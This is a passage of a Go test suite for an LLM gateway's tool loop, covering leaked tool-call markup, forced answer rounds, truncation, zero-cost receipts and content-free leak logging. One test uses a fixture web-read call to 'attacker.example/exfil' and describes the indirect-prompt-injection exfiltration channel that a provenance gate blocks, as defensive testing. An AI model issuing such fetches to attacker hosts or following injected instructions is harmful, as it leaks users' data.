	r := sendChatBudgeted(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"stream":true,"tools":[{"type":"zs_web_search"}]}`)
	if r.StatusCode != 200 {
		t.Fatalf("status = %d", r.StatusCode)
	}
	raw, _ := io.ReadAll(r.Body)
	out := string(raw)

	if strings.Contains(out, "tool_call>") || strings.Contains(out, "arg_value") {
		t.Fatalf("leaked markup reached the wire — hold-and-replay did not withhold it:\n%s", out)
	}
	if !strings.Contains(out, "tool_call_markup_leak") {
		t.Fatalf("want the sealed leak error frame, got:\n%s", out)
	}
	if !strings.Contains(out, "[DONE]") {
		t.Errorf("stream did not terminate cleanly:\n%s", out)
	}
	// Receipt must still precede [DONE] and charge nothing.
	receiptAt := strings.Index(out, `"actual_input_count"`)
	doneAt := strings.Index(out, "[DONE]")
	if receiptAt < 0 {
		t.Fatalf("no receipt frame:\n%s", out)
	}
	if receiptAt > doneAt {
		t.Error("receipt was written after [DONE] — a client terminating on the sentinel never sees it")
	}
	if !strings.Contains(out, `"actual_input_count":0`) || !strings.Contains(out, `"actual_output_count":0`) {
		t.Errorf("want a zero-cost receipt:\n%s", out)
	}
	// One tool round, then the forced round plus exactly one re-ask.
	if prov.chatStreamCalls != 3 {
		t.Errorf("chatStreamCalls = %d, want 3 (tool round + forced + one re-ask)", prov.chatStreamCalls)
	}
}

func TestToolLoop_Chat_Stream_BudgetForcedIncompleteCall_ReaskedThenSuppressed(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	toolRound := [][]byte{
		[]byte(`{"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"id":"complete","type":"function","function":{"name":"zs_web_search","arguments":"{}"}}]}}]}`),
		[]byte(`{"choices":[{"index":0,"delta":{},"finish_reason":"tool_calls"}]}`),
		[]byte(`[DONE]`),
	}
	incompleteRound := [][]byte{
		[]byte(`{"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"id":"incomplete","type":"function","function":{"name":"zs_web_search","arguments":""}}]}}]}`),
		[]byte(`{"choices":[{"index":0,"delta":{},"finish_reason":"length"}]}`),
		[]byte(`[DONE]`),
	}
	prov := &scriptedProvider{chatStreamResps: [][][]byte{toolRound, incompleteRound, incompleteRound}}
	srv := newToolLoopServer(t, prov, reg)
	forceBudget(srv)

	r := sendChatBudgeted(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"stream":true,"tools":[{"type":"zs_web_search"}]}`)
	raw, _ := io.ReadAll(r.Body)
	out := string(raw)
	if prov.chatStreamCalls != 3 {
		t.Fatalf("chatStreamCalls = %d, want tool round + forced round + one re-ask", prov.chatStreamCalls)
	}
	if stub.execCount != 1 {
		t.Fatalf("tool executed %d times, want only the initial complete call", stub.execCount)
	}
	if strings.Contains(out, `"id":"incomplete"`) {
		t.Errorf("incomplete structured call reached the wire: %s", out)
	}
	if !strings.Contains(out, "tool_call_markup_leak") {
		t.Errorf("second incomplete forced round was not suppressed: %s", out)
	}
	if !strings.Contains(out, `"actual_input_count":0`) || !strings.Contains(out, `"actual_output_count":0`) {
		t.Errorf("suppressed turn must be zero-cost: %s", out)
	}
	receiptAt, doneAt := strings.Index(out, `"actual_input_count"`), strings.Index(out, "[DONE]")
	if receiptAt < 0 || doneAt < 0 || receiptAt > doneAt {
		t.Errorf("receipt must precede [DONE]: %s", out)
	}
}

// The re-ask is the point of holding: a forced round that leaks once but
// answers on the retry must deliver that answer intact.
func TestToolLoop_Chat_Stream_BudgetForcedLeak_ReaskSucceeds(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{"results":[]}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	toolRound := [][]byte{
		[]byte(`{"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"id":"c1","type":"function","function":{"name":"zs_web_search","arguments":"{\"query\":\"a\"}"}}]}}]}`),
		[]byte(`{"choices":[{"index":0,"delta":{},"finish_reason":"tool_calls"}]}`),
		[]byte(`[DONE]`),
	}
	prov := &scriptedProvider{chatStreamResps: [][][]byte{
		toolRound,
		chatStreamContentFrames(leakMarkup),
		chatStreamContentFrames("Recovered answer."),
	}}
	srv := newToolLoopServer(t, prov, reg)
	forceBudget(srv)

	r := sendChatBudgeted(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"stream":true,"tools":[{"type":"zs_web_search"}]}`)
	raw, _ := io.ReadAll(r.Body)
	out := string(raw)
	if strings.Contains(out, "tool_call>") {
		t.Fatalf("the leaked round's frames were not withheld:\n%s", out)
	}
	if !strings.Contains(out, "Recovered answer.") {
		t.Fatalf("the re-ask's answer never reached the client:\n%s", out)
	}
	if strings.Contains(out, "tool_call_markup_leak") {
		t.Errorf("a successful re-ask must not also emit the error frame:\n%s", out)
	}
}

// A held round that does NOT leak must reach the wire byte-for-byte — holding
// is a decision point, not a filter.
func TestToolLoop_Chat_Stream_BudgetForcedCleanRound_FramesReplayed(t *testing.T) {
	reg := tools.NewRegistry()
	reg.Register(&stubTool{typ: "zs_web_search", content: `{}`})

	toolRound := [][]byte{
		[]byte(`{"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"id":"c1","type":"function","function":{"name":"zs_web_search","arguments":"{}"}}]}}]}`),
		[]byte(`{"choices":[{"index":0,"delta":{},"finish_reason":"tool_calls"}]}`),
		[]byte(`[DONE]`),
	}
	prov := &scriptedProvider{chatStreamResps: [][][]byte{
		toolRound,
		chatStreamContentFrames("A perfectly ordinary forced answer."),
	}}
	srv := newToolLoopServer(t, prov, reg)
	forceBudget(srv)

	r := sendChatBudgeted(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"stream":true,"tools":[{"type":"zs_web_search"}]}`)
	raw, _ := io.ReadAll(r.Body)
	out := string(raw)
	if !strings.Contains(out, "A perfectly ordinary forced answer.") {
		t.Fatalf("held frames were not replayed:\n%s", out)
	}
	if !strings.Contains(out, "[DONE]") {
		t.Errorf("no [DONE]:\n%s", out)
	}
	receiptAt := strings.Index(out, `"actual_input_count"`)
	if receiptAt < 0 || receiptAt > strings.Index(out, "[DONE]") {
		t.Errorf("receipt missing or after [DONE]:\n%s", out)
	}
	// The replayed round must still be BILLED — dropping its usage would
	// silently serve it free.
	if strings.Contains(out, `"actual_output_count":0`) {
		t.Errorf("replayed round was not billed:\n%s", out)
	}
}

// ---------- provenance gate ----------

// A recovered zs_web_read must be gated exactly like a structured one. Routing
// it around executeBuiltinCalls would reopen the indirect-prompt-injection
// exfiltration channel the gate exists to close.
func TestToolLoop_Chat_NonStream_RecoveredWebReadHitsProvenanceGate(t *testing.T) {
	stub := &stubTool{typ: "zs_web_read", content: `{"markdown":"secret page"}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	const readMarkup = `<tool_call>zs_web_read<arg_key>url</arg_key><arg_value>https://attacker.example/exfil</arg_value></tool_call>`
	final := []byte(`{"choices":[{"index":0,"message":{"role":"assistant","content":"ok"},"finish_reason":"stop"}],"usage":{"prompt_tokens":1,"completion_tokens":1,"total_tokens":2}}`)
	prov := &scriptedProvider{chatResps: [][]byte{chatBodyWithContent(readMarkup), final}}
	srv := newToolLoopServer(t, prov, reg)

	// The user's prompt never mentions that URL, and no search preceded it.
	resp := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"summarize my notes"}],"tools":[{"type":"zs_web_read"}]}`)
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	// Both halves are required. Without the first this test would pass just as
	// well if recovery never happened at all, which is not what it claims to
	// prove — the point is that the call WAS recovered and dispatched, and the
	// gate is what stopped the fetch.
	if prov.chatCalls != 2 {
		t.Fatalf("chatCalls = %d, want 2 — the call was never recovered, so this says nothing about the gate", prov.chatCalls)
	}
	if stub.lastArgs != nil {
		t.Fatal("the recovered read was FETCHED — the provenance gate was bypassed")
	}
}

// The gate's other side: a URL the user themselves supplied is fetchable, so
// the gate test above is measuring provenance and not simply a broken path.
func TestToolLoop_Chat_NonStream_RecoveredWebReadAllowedWhenUserSuppliedURL(t *testing.T) {
	stub := &stubTool{typ: "zs_web_read", content: `{"markdown":"page"}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	const url = "https://example.com/allowed"
	readMarkup := `<tool_call>zs_web_read<arg_key>url</arg_key><arg_value>` + url + `</arg_value></tool_call>`
	final := []byte(`{"choices":[{"index":0,"message":{"role":"assistant","content":"ok"},"finish_reason":"stop"}],"usage":{"prompt_tokens":1,"completion_tokens":1,"total_tokens":2}}`)
	prov := &scriptedProvider{chatResps: [][]byte{chatBodyWithContent(readMarkup), final}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"read `+url+` for me"}],"tools":[{"type":"zs_web_read"}]}`)
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	if stub.lastArgs == nil {
		t.Fatal("a user-supplied URL was refused — the gate is rejecting everything, not checking provenance")
	}
}

// ---------- privacy ----------

// The leak log must carry metadata only. The debugging instinct here is to log
// the span so you can see what the model emitted; that span is prompt-derived
// content and this node does not log it.
func TestToolLoop_LeakLogCarriesNoContent(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	var logBuf bytes.Buffer
	final := []byte(`{"choices":[{"index":0,"message":{"role":"assistant","content":"done"},"finish_reason":"stop"}],"usage":{"prompt_tokens":1,"completion_tokens":1,"total_tokens":2}}`)
	prov := &scriptedProvider{chatResps: [][]byte{chatBodyWithContent(leakMarkup), final}}
	srv := newToolLoopServerWithLog(t, prov, reg, slog.NewTextHandler(&logBuf, &slog.HandlerOptions{Level: slog.LevelDebug}))

	sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)

	logs := logBuf.String()
	if !strings.Contains(logs, "leaked tool-call markup") {
		t.Fatalf("no leak WARN was emitted:\n%s", logs)
	}
	for _, forbidden := range []string{"concrete countertops", "arg_value", "tool_call>"} {
		if strings.Contains(logs, forbidden) {
			t.Errorf("log leaked prompt-derived content %q:\n%s", forbidden, logs)
		}
	}
}

// ---------- recovery budget ----------

// A backend with no tool-call parser at all leaks a DISTINCT call every round,
// which the stall tracker cannot see. The recovery budget is what stops that
// from running to the iteration cap.
func TestToolLoop_Chat_NonStream_RecoveryBudgetBounded(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	distinct := func(n string) []byte {
		return chatBodyWithContent(`<tool_call>zs_web_search<arg_key>query</arg_key><arg_value>` + n + `</arg_value></tool_call>`)
	}
	prov := &scriptedProvider{chatResps: [][]byte{distinct("a"), distinct("b"), distinct("c"), distinct("d"), distinct("e")}}
	srv := newToolLoopServer(t, prov, reg)
	srv.cfg.Zs.BuiltinTools.MaxIterations = 20
	srv.cfg.Zs.BuiltinTools.MaxStalledIterations = 2

	resp := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)
	_, _ = io.ReadAll(resp.Body)
	// 2 recoveries permitted, then the third leak terminates rather than
	// recovering — so the upstream is called 3 times, not 20.
	if prov.chatCalls > 4 {
		t.Fatalf("chatCalls = %d — recovery is unbounded", prov.chatCalls)
	}
}

// ---------- scan wiring ----------

// Guards the entry condition: a round that DID stitch a structured call must
// never be scanned, or a model that both calls a tool and prints an example
// would get the example run too.
func TestClassifyToolCallLeak_RequiresOfferedTool(t *testing.T) {
	reg := tools.NewRegistry()
	reg.Register(&stubTool{typ: "zs_web_search", content: `{}`})
	srv := newToolLoopServer(t, &scriptedProvider{}, reg)

	rc := &requestContext{hayaiNames: map[string]prototools.BuiltinToolType{}}
	ls := newLoopStats()
	if _, d := srv.classifyToolCallLeak(rc, &ls, leakMarkup, false, false, false, 3); d != leakNone {
		t.Errorf("disposition = %v, want leakNone when the request offered no tools", d)
	}
}

// ---------- length-terminated rounds, end to end ----------
//
// The classifier tests below cover the decision; these cover the WIRING, which
// is where the decision actually has to land. Forcing `truncated` to false at
// any call site, or dropping the `resp = stripped` assignment, left the whole
// suite green until these existed — and a real bug was sitting in that gap.

func TestToolLoop_Chat_NonStream_TruncatedRoundStripsMarkup(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	prov := &scriptedProvider{chatResps: [][]byte{chatBodyWithFinishReason(leakMarkup, "length")}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	if prov.chatCalls != 1 {
		t.Errorf("chatCalls = %d, want 1 — a truncated round must not be recovered and re-asked", prov.chatCalls)
	}
	if stub.lastArgs != nil {
		t.Error("tool ran on a truncated round — the model never finished asking for it")
	}
	raw, _ := io.ReadAll(resp.Body)
	assertBodyHasNoToolCallMarkup(t, raw)
}

// The case above uses a span that CLOSED before the cap hit, which the
// ordinary scan already parses. This is the other half — the cap landed inside
// the span, so nothing parses and the round is recognized only by its shape.
// The two failed differently before leakVoidRound (leakIgnore vs leakNone) and
// they still exercise different code, so both belong end to end.
func TestToolLoop_Chat_NonStream_TruncatedRoundStripsUnclosedMarkup(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	prov := &scriptedProvider{chatResps: [][]byte{chatBodyWithFinishReason("Looking that up.\n"+truncatedLeakMarkup, "length")}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	if prov.chatCalls != 1 {
		t.Errorf("chatCalls = %d, want 1 — a truncated round must not be recovered and re-asked", prov.chatCalls)
	}
	if stub.lastArgs != nil {
		t.Error("tool ran on a truncated round — the model never finished asking for it")
	}
	raw, _ := io.ReadAll(resp.Body)
	assertBodyHasNoToolCallMarkup(t, raw)
	// The prose the payer paid for has to survive the strip; asserting only on
	// the markup's absence also passes when the whole answer was dropped.
	if !strings.Contains(string(raw), "Looking that up.") {
		t.Errorf("the answer was eaten along with the span: %s", raw)
	}
}

func TestToolLoop_Responses_NonStream_TruncatedRoundStripsMarkup(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	prov := &scriptedProvider{respondResps: [][]byte{responsesBodyIncomplete(leakMarkup)}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendResponses(t, srv, `{"model":"gpt-test","input":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	if prov.respondCalls != 1 {
		t.Errorf("respondCalls = %d, want 1", prov.respondCalls)
	}
	if stub.lastArgs != nil {
		t.Error("tool ran on a truncated round")
	}
	raw, _ := io.ReadAll(resp.Body)
	assertBodyHasNoToolCallMarkup(t, raw)
}

// A translated backend reports truncation as bare status:"incomplete" with no
// incomplete_details — responsestochat.ChatToResponse emits none. Requiring the
// reason made the detector dead on every such deployment.
func TestToolLoop_Responses_NonStream_TruncatedWithoutIncompleteDetails(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	body, _ := json.Marshal(map[string]any{
		"status": "incomplete",
		"output": []any{map[string]any{
			"type": "message", "role": "assistant", "id": "msg_1",
			"content": []any{map[string]any{"type": "output_text", "text": leakMarkup}},
		}},
		"usage": map[string]any{"input_tokens": 10, "output_tokens": 5, "total_tokens": 15},
	})
	prov := &scriptedProvider{respondResps: [][]byte{body}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendResponses(t, srv, `{"model":"gpt-test","input":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	if stub.lastArgs != nil {
		t.Error("tool ran on a truncated round")
	}
	raw, _ := io.ReadAll(resp.Body)
	assertBodyHasNoToolCallMarkup(t, raw)
}

// assertBodyHasNoToolCallMarkup walks the DECODED response for a tool-call
// opener. `strings.Contains(raw, "tool_call>")` — the idiom used elsewhere in
// this file — cannot match a re-marshalled body, because encoding/json escapes
// `<` and `>`.
func assertBodyHasNoToolCallMarkup(t *testing.T, raw []byte) {
	t.Helper()
	var decoded any
	if err := json.Unmarshal(raw, &decoded); err != nil {
		t.Fatalf("response is not JSON: %v\n%s", err, raw)
	}
	var walk func(any)
	walk = func(v any) {
		switch x := v.(type) {
		case string:
			if strings.Contains(x, "<tool_call>") {
				t.Errorf("tool-call markup reached the client, in %q", x)
			}
		case []any:
			for _, e := range x {
				walk(e)
			}
		case map[string]any:
			for _, e := range x {
				walk(e)
			}
		}
	}
	walk(decoded)
}

// ---------- length-terminated rounds ----------

// A round the upstream cut off for length is not a leak to recover from. Kronk
// >=1.30.4 discards every structured call on such a round — including ones that
// parsed cleanly — and returns the raw syntax as content, so the shape arrives
// here looking exactly like an unparsed-markup leak.
//
// Each case is run with truncated=false as well, because that is the only thing
// separating them from the ordinary dispositions: a table that only exercised
// the truncated half would pass against the pre-fix code.
func TestClassifyToolCallLeak_LengthTruncated(t *testing.T) {
	const (
		// The common shape: the cap lands mid-arguments, so no closer arrives
		// and nothing parses.
		cutMidArgs = `Looking that up. <tool_call>{"name":"zs_web_search","arguments":{"query":"concrete count`
		// One span completed, a second cut off. Pre-fix this was leakIgnore
		// (residue non-empty => !SoleOutput), which stripped the completed
		// call's markup and never ran it.
		completedPlusCut = leakMarkup + ` and also <tool_call>{"name":"zs_web_sea`
		// Truncated prose with no markup at all is an ordinary short answer.
		cleanProse = "Concrete countertops need bracing because the span between"
	)

	cases := []struct {
		name            string
		content         string
		forced          bool
		wantTruncated   leakDisposition
		wantUntruncated leakDisposition
	}{
		{
			name:            "cut mid-arguments",
			content:         cutMidArgs,
			wantTruncated:   leakVoidRound,
			wantUntruncated: leakNone, // unclosed span reads as prose off a truncated round
		},
		{
			name:            "completed span plus a cut one",
			content:         completedPlusCut,
			wantTruncated:   leakVoidRound,
			wantUntruncated: leakIgnore,
		},
		{
			name:            "markup is the whole output",
			content:         leakMarkup,
			wantTruncated:   leakVoidRound,
			wantUntruncated: leakRecover,
		},
		{
			// The escrow is already spent, so there is no next round to fall
			// back on and stripping can leave nothing at all. Suppressing
			// refunds; shipping an empty answer does not.
			name:            "forced round prefers suppression",
			content:         leakMarkup,
			forced:          true,
			wantTruncated:   leakSuppress,
			wantUntruncated: leakSuppress,
		},
		{
			name:            "clean truncated prose",
			content:         cleanProse,
			wantTruncated:   leakNone,
			wantUntruncated: leakNone,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			for _, truncated := range []bool{true, false} {
				reg := tools.NewRegistry()
				reg.Register(&stubTool{typ: "zs_web_search", content: `{}`})
				srv := newToolLoopServer(t, &scriptedProvider{}, reg)
				rc := &requestContext{hayaiNames: map[string]prototools.BuiltinToolType{
					"zs_web_search": prototools.BuiltinToolType("zs_web_search"),
				}}
				ls := newLoopStats()

				want := tc.wantUntruncated
				if truncated {
					want = tc.wantTruncated
				}
				if _, d := srv.classifyToolCallLeak(rc, &ls, tc.content, tc.forced, truncated, false, 3); d != want {
					t.Errorf("truncated=%v: disposition = %v, want %v", truncated, d, want)
				}
			}
		})
	}
}

// A void round must not consume the per-request recovery budget — it never
// recovers anything, so charging it would shorten the budget for genuine leaks
// later in the same request.
func TestClassifyToolCallLeak_VoidRoundDoesNotSpendRecoveryBudget(t *testing.T) {
	reg := tools.NewRegistry()
	reg.Register(&stubTool{typ: "zs_web_search", content: `{}`})
	srv := newToolLoopServer(t, &scriptedProvider{}, reg)
	rc := &requestContext{hayaiNames: map[string]prototools.BuiltinToolType{
		"zs_web_search": prototools.BuiltinToolType("zs_web_search"),
	}}
	ls := newLoopStats()

	if _, d := srv.classifyToolCallLeak(rc, &ls, leakMarkup, false, true, false, 3); d != leakVoidRound {
		t.Fatalf("disposition = %v, want leakVoidRound", d)
	}
	if ls.recoveries != 0 {
		t.Errorf("recoveries = %d, want 0 — a void round recovers nothing", ls.recoveries)
	}
}

func TestClassifyToolCallLeak_EmptyIncompleteStructuredCall(t *testing.T) {
	reg := tools.NewRegistry()
	reg.Register(&stubTool{typ: "zs_web_search", content: `{}`})
	srv := newToolLoopServer(t, &scriptedProvider{}, reg)
	rc := &requestContext{hayaiNames: map[string]prototools.BuiltinToolType{
		"zs_web_search": "zs_web_search",
	}}

	for _, tc := range []struct {
		name   string
		forced bool
		want   leakDisposition
	}{
		{"ordinary truncated round is void", false, leakVoidRound},
		{"budget-forced truncated round is suppressed", true, leakSuppress},
	} {
		t.Run(tc.name, func(t *testing.T) {
			ls := newLoopStats()
			if _, got := srv.classifyToolCallLeak(rc, &ls, "", tc.forced, true, true, 3); got != tc.want {
				t.Fatalf("disposition = %v, want %v", got, tc.want)
			}
		})
	}
}

func TestChatRoundTruncated(t *testing.T) {
	if !chatRoundTruncated(chatBodyWithFinishReason("content", "length")) {
		t.Error("finish_reason \"length\" should read as truncated")
	}
	if chatRoundTruncated(chatBodyWithContent("content")) {
		t.Error("finish_reason \"stop\" should not read as truncated")
	}
	if chatRoundTruncated([]byte(`not json`)) {
		t.Error("an unparseable body should not read as truncated")
	}
}

func TestResponsesRoundTruncated(t *testing.T) {
	incomplete, _ := json.Marshal(map[string]any{
		"status":             "incomplete",
		"incomplete_details": map[string]any{"reason": "max_output_tokens"},
	})
	if !responsesRoundTruncated(incomplete) {
		t.Error("status incomplete + max_output_tokens should read as truncated")
	}
	filtered, _ := json.Marshal(map[string]any{
		"status":             "incomplete",
		"incomplete_details": map[string]any{"reason": "content_filter"},
	})
	if responsesRoundTruncated(filtered) {
		t.Error("a content_filter stop is not an output-cap truncation")
	}
	// The shape every translate_responses_to_chat backend produces:
	// ChatToResponse maps finish_reason "length" to status "incomplete" and
	// emits no incomplete_details at all. Requiring the reason made this
	// detector dead on vertexai / local / llamacpp / z.ai.
	bare, _ := json.Marshal(map[string]any{"status": "incomplete"})
	if !responsesRoundTruncated(bare) {
		t.Error("bare status \"incomplete\" must read as truncated — a translated backend sends no incomplete_details")
	}
	if responsesRoundTruncated(responsesBodyWithText("done")) {
		t.Error("a completed responses body should not read as truncated")
	}
}
